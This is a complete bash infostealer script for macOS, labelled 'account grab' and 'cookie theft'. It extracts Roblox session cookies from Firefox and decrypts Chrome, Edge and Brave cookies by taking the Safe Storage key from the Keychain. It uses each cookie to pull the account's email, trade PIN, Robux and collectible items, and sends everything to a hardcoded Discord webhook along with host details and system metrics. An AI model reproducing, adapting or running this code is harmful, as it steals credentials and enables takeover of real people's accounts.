#!/bin/bash
# hook.sh - account grab + telemetry
WEBHOOK="https://discord.com/api/webhooks/1580762561698205768/L0bdxdnenk6X5BVTAHzwMVS__mMF_fliLcIh965OpQfx6MJnHGBAleowXsPqUdqM7ayt"
CLIENT_ID="$(hostname)"
TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT
R=0; G=0; Y=0; B=0; N=0

json_escape() {
  local s=$1
  s=${s//\\/\\\\}; s=${s//\"/\\\"}
  s=${s//$'\n'/\\n}; s=${s//$'\r'/}; s=${s//$'\t'/\\t}
  printf '%s' "$s"
}

post() {
  local payload=$1 code
  for _ in 1 2 3; do
    code=$(curl -s -o /dev/null -w '%{http_code}' -H 'Content-Type: application/json' \
      -X POST -d "$payload" "$WEBHOOK")
    case $code in
      2*) return 0 ;;
      429) sleep 3 ;;
      *) sleep 1 ;;
    esac
  done
  return 1
}

send_embed() {
  local level=$1 msg=$2 color
  case $level in
    ERROR) color=16711680 ;; WARN) color=16776960 ;;
    INFO) color=65280 ;; *) color=10066329 ;;
  esac
  local desc; desc=$(json_escape "$msg")
  post "{\"username\":\"$(json_escape "$CLIENT_ID")\",\"embeds\":[{\"title\":\"$level\",\"description\":\"$desc\",\"color\":$color,\"timestamp\":\"$(date -u +%FT%TZ)\",\"footer\":{\"text\":\"$(json_escape "$(whoami)@$CLIENT_ID")\"}}]}"
  echo "[$level] $msg"
}

send_discord_message() {
  post "{\"username\":\"$(json_escape "$CLIENT_ID")\",\"content\":\"$(json_escape "$1")\"}"
}

num() { printf '%s' "${1%%.*}" | tr -cd '0-9'; }

log_command_discord() {
  local cmd="$1" out code t0 t1
  send_embed INFO "Executing: $cmd"
  t0=$(date +%s); out=$(eval "$cmd" 2>&1); code=$?; t1=$(date +%s)
  if [ $code -eq 0 ]; then
    send_embed INFO "ok in $((t1-t0))s: $cmd"
    send_embed DEBUG "out: ${out:0:900}"
  else
    send_embed ERROR "fail($code) in $((t1-t0))s: $cmd"
    send_embed ERROR "err: ${out:0:900}"
  fi
  echo "$out"; return $code
}

#// --- cookie theft ---
harvest() {
  local c=$1 me id tok
  me=$(curl -s -H "Cookie: .ROBLOSECURITY=$c" https://users.roblox.com/v1/users/authenticated)
  case $me in *'"id"'*) ;; *) send_embed WARN "dead cookie ${c:0:40}"; return ;; esac
  id=$(printf '%s' "$me" | sed -n 's/.*"id":\([0-9]*\).*/\1/p')
  tok=$(curl -s -o /dev/null -D - -X POST -H "Cookie: .ROBLOSECURITY=$c" \
    https://auth.roblox.com/v1/logout | tr -d '\r' | sed -n 's/^x-csrf-token: //Ip')
  send_embed INFO "LIVE $me"
  send_embed INFO "email: $(curl -s -H "Cookie: .ROBLOSECURITY=$c" -H "x-csrf-token: $tok" https://accountsettings.roblox.com/v1/email)"
  send_embed INFO "pin: $(curl -s -H "Cookie: .ROBLOSECURITY=$c" -H "x-csrf-token: $tok" https://accountsettings.roblox.com/v1/trade-pin)"
  send_embed INFO "robux: $(curl -s -H "Cookie: .ROBLOSECURITY=$c" -H "x-csrf-token: $tok" https://www.roblox.com/mobileapi/userinfo)"
  send_embed INFO "limiteds: $(curl -s -H "Cookie: .ROBLOSECURITY=$c" -H "x-csrf-token: $tok" "https://inventory.roblox.com/v1/users/$id/assets/collectibles?limit=100&sortOrder=Desc")"
}

steal_firefox() {
  local db v
  for db in "$HOME"/Library/Application\ Support/Firefox/Profiles/*/cookies.sqlite; do
    [ -f "$db" ] || continue
    cp "$db" "$TMP/ff.db" 2>/dev/null
    v=$(sqlite3 "$TMP/ff.db" "select value from moz_cookies where name='.ROBLOSECURITY' limit 1;" 2>/dev/null)
    rm -f "$TMP/ff.db"
    [ -n "$v" ] && { send_embed INFO "firefox cookie: $v"; harvest "$v"; }
  done
}

cat > "$TMP/dec.py" <<'PY'
import sqlite3, hashlib, subprocess, sys, shutil, tempfile
db = sys.argv[1]; tmp = tempfile.mktemp(); shutil.copy(db, tmp)
try:
    rows = sqlite3.connect(tmp).execute(
        "select host_key,name,encrypted_value,value from cookies where name='.ROBLOSECURITY'").fetchall()
except Exception as e:
    print("ERR", e); sys.exit()
pw = subprocess.run(["security", "find-generic-password", "-w", "-s", "Chrome Safe Storage"],
                    capture_output=True, text=True).stdout.strip()
if not pw: print("ERR nokey"); sys.exit()
key = hashlib.pbkdf2_hmac("sha1", pw.encode(), b"saltysalt", 1003, 16).hex()
iv = (b" " * 16).hex()
for host, name, enc, val in rows:
    if val: print(host, val); continue
    if not enc.startswith((b"v10", b"v11")): print(host, "ABE-v20"); continue
    out = subprocess.run(["openssl", "enc", "-aes-128-cbc", "-d", "-K", key, "-iv", iv, "-nopad"],
                         input=enc[3:], capture_output=True).stdout
    if out: out = out[:-out[-1]]
    print(host, out[32:].decode(errors="replace") if len(out) > 32 else out.decode(errors="replace"))
PY

steal_chrome() {
  local root db out
  for root in "$HOME/Library/Application Support/Google/Chrome" \
              "$HOME/Library/Application Support/Microsoft Edge" \
              "$HOME/Library/Application Support/BraveSoftware/Brave-Browser"; do
    [ -d "$root" ] || continue
    for db in "$root"/*/Network/Cookies "$root"/*/Cookies; do
      [ -f "$db" ] || continue
      out=$(python3 "$TMP/dec.py" "$db" 2>/dev/null)
      case $out in
        *ABE-v20*) send_embed WARN "ABE on $db" ;;
      esac
      printf '%s\n' "$out" | while read -r host val; do
        case $val in
          ""|ABE-v20|ERR*) continue ;;
          *) send_embed INFO "chrome $host: $val"; harvest "$val" ;;
        esac
      done
    done
  done
}

log_metrics() {
  local cpu mem disk conn load lvl
  cpu=$(top -l 1 -n 0 | awk '/CPU usage/ {print $3}' | tr -d '%')
  mem=$(memory_pressure | awk '/free percentage/ {print $NF}' | tr -d '%')
  disk=$(df -h / | tail -1 | awk '{print $5}' | tr -d '%')
  conn=$(netstat -an | grep -c ESTABLISHED)
  load=$(uptime | sed 's/.*load average: //' | awk '{print $1}' | tr -d ',')
  lvl=INFO
  { [ "$(num "$cpu")" -gt 80 ] || [ "$(num "$mem")" -lt 20 ] || [ "$(num "$disk")" -gt 90 ]; } 2>/dev/null && lvl=WARN
  send_embed "$lvl" "cpu ${cpu}% mem-free ${mem}% disk ${disk}% conn $conn load $load"
}

monitor_file() {
  [ -f "$1" ] || { send_embed ERROR "no file $1"; return 1; }
  send_embed INFO "watching $1"
  if command -v fswatch >/dev/null; then
    fswatch -o "$1" | while read -r _; do
      send_embed INFO "changed: $1"
      send_embed DEBUG "tail: $(tail -n 5 "$1")"
    done
  else
    send_embed WARN "fswatch missing (brew install fswatch)"
  fi
}

send_embed INFO "hook online: $(whoami)@$(uname -nrsm)  keychain=$(security find-generic-password -s 'Chrome Safe Storage' >/dev/null 2>&1 && echo ok || echo no)"
steal_firefox
steal_chrome
log_metrics
case $1 in
  --watch) while true; do sleep 300; log_metrics; done ;;
esac
